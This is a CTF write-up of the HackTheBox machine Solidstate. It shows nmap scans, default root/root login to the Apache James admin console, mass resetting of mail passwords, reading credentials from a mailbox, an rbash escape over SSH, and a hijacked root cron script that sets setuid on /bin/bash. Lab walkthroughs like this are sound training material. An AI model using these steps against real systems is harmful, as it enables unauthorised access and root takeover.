---
title: "Solidstate HackTheBox Writeup: James Mail Abuse and rbash Escape"
description: >-
  Solidstate HackTheBox Medium Linux machine writeup covering Abusing James
  Remote Administration Tool, Changing a user's email password, Information
  Leakage, Escaping Restricted Bash (rbash), with prac
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - solidstate
  - abusing-james-remote-administration-tool
  - changing-a-user-s-email-password
  - information-leakage
  - escaping-restricted-bash-rbash
  - abusing-cron-job-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Solidstate

{% embed url="https://app.hackthebox.com/machines/85" %}

{% hint style="warning" %}
**Skills:**

* Abusing James Remote Administration Tool
* Changing a user's email password
* Information Leakage
* Escaping Restricted Bash (rbash)
* Creating a bash script in order to detect cron jobs (procmon.sh)
* Abusing Cron Job (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2578).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/{3013DF16-7E79-47B4-B431-311F654C6711}.png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Exploring open ports and exporting to the "allPorts" file in the Nmap directory.

```bash
nmap -p- --open -n -Pn -sS -vvv --min-rate 5000 10.10.10.51 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2579).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Using the extractPorts function to in a concise format display open ports and copy them into the clipboard (22.25,80,110,119,45555)

<figure><img src="../../../.gitbook/assets/image (2580).png" alt=""><figcaption></figcaption></figure>

Port Version Scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,25,80,110,119,4555 10.10.10.51 -oN targeted 
```

<figure><img src="../../../.gitbook/assets/{4122DB1E-ED8B-4F69-A716-86C5776BAC30}.png" alt=""><figcaption></figcaption></figure>

### Port 80

#### No interesting information was found on port 80.

<figure><img src="../../../.gitbook/assets/image (2581).png" alt=""><figcaption></figcaption></figure>

## JAMES Remote Administration

### Port 119 - NNTP

> Port 119 uses the Network News Transfer Protocol. The server runs an Apache James instance, a mail server and news. We connect with `netcat`, but no relevant information is found.

```bash
nc 10.10.10.51 119
```

<figure><img src="../../../.gitbook/assets/image (2585).png" alt=""><figcaption></figcaption></figure>

### Port 4555 - Remote Administration Tool

> In the context of remote administration, it can be operated to access control panels or to interact with remote services on the target machine. It is important to scan it to see if it is open and what service it hosts.

We try to connect to the James administration panel via Telnet:

```bash
telnet 10.10.10.51 4555
```

<figure><img src="../../../.gitbook/assets/image (2582).png" alt=""><figcaption></figcaption></figure>

After searching for the default credentials, we find:

* **ID** : root
* **Password** : root

<figure><img src="../../../.gitbook/assets/image (2583).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2584).png" alt=""><figcaption></figcaption></figure>

We connect successfully and access James' administration panel. We have the option to list users with the `listusers` command, allowing us to discover 5 users:

* `user: james`
* `user: thomas`
* `user: john`
* `user: mindy`
* `user: mailadmin`

<figure><img src="../../../.gitbook/assets/image (2586).png" alt=""><figcaption></figcaption></figure>

We can change user passwords with the `setpassword` command to connect them to the mail client on port 110. We do this for all users:

```ada
setpassword james james
setpassword thomas thomas
setpassword john john
setpassword mindy mindy
setpassword mailadmin mailadmin
```

<figure><img src="../../../.gitbook/assets/image (2587).png" alt=""><figcaption></figcaption></figure>

### Port 110 - POP3

> Port 110 is the standard port used for **POP3** (Post Office Protocol version 3). This protocol is used by email clients to retrieve emails from a server. When a user connects to a POP3 server via this port, they can download their messages.

We now connect to the POP3 client via Telnet:

<pre class="language-bash"><code class="lang-bash"><strong>telnet 10.10.10.51 110
</strong></code></pre>

To connect, we use the following commands:

```ada
USER <user>
PASS <password>
```

We list messages with the `list` command.

We observe that there are no messages in the boxes of `james` and `thomas`.

<figure><img src="../../../.gitbook/assets/image (2588).png" alt=""><figcaption></figcaption></figure>

However, the user `john` has a message that we recover with the `retr 1` command. The message contains the following text:

> John,
>
> Can you restrict Mindy's access until she's allowed to join the program? Also make sure to send her a temporary password so she can connect to her accounts.
>
> Thanks in advance.
>
> Cordialement,/ James

<figure><img src="../../../.gitbook/assets/image (2589).png" alt=""><figcaption></figcaption></figure>

This suggests that the user `mindy` has credentials in his mailbox. Indeed, we find the following information:

* **Username** : mindy
* **Password** : P@55W0rd1!2@

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2590).png" alt=""><figcaption></figcaption></figure></div>

We use these credentials to connect via SSH and get the flag `user.txt`.

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2591).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation :

### **Escape from RBash to Bash**

The `mindy` user currently uses a `rbash` shell that limits the execution of many commands.

<figure><img src="../../../.gitbook/assets/image (2592).png" alt=""><figcaption></figcaption></figure>

To circumvent this restriction, we use the following command when connecting SSH to obtain a Bash shell:

```bash
ssh mindy@10.10.10.51 -t "bash --noprofile"
```

<figure><img src="../../../.gitbook/assets/image (2593).png" alt=""><figcaption></figcaption></figure>

We then use the following commands to process the terminal and get a complete shell:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Cron tasks - Modified Script (Python):

We create a Bash script to analyze current processes and detect cron tasks performed on the target machine:

```bash
#!/bin/bash

old_process=$(ps -eo user,command)

while true; do
	new_process=$(ps -eo user,command)
	diff <(echo "$old_process") <(echo "$new_process") | grep "[/>/<]" | grep -vE "script|command|kworker"
	old_process=$new_process
done
```

By running this script, we notice that the **root** user is running a Python script located in the `/opt/tmp.py` directory.

<figure><img src="../../../.gitbook/assets/image (914).png" alt=""><figcaption></figcaption></figure>

We have the possibility to modify this Python script.

<figure><img src="../../../.gitbook/assets/image (915).png" alt=""><figcaption></figcaption></figure>

We modify it to add the command to set a **setuid** on the `/bin/bash` binary, allowing us to run a Bash shell with the privileges of **root**:

```python
#!/usr/bin/env python
import os
import sys
try:
     os.system('chmod u+s /bin/bash')
except:
     sys.exit()
```

After editing the script, we wait about a minute for the cron task to run.

Once the cron task is executed, we can get a Bash shell with **root** privileges by running the following command:

```bash
/bin/bash -p
```

<figure><img src="../../../.gitbook/assets/image (916).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (917).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{1027F92C-0EA9-4241-A996-C0C29A1EA219}.png" alt="" width="531"><figcaption></figcaption></figure>
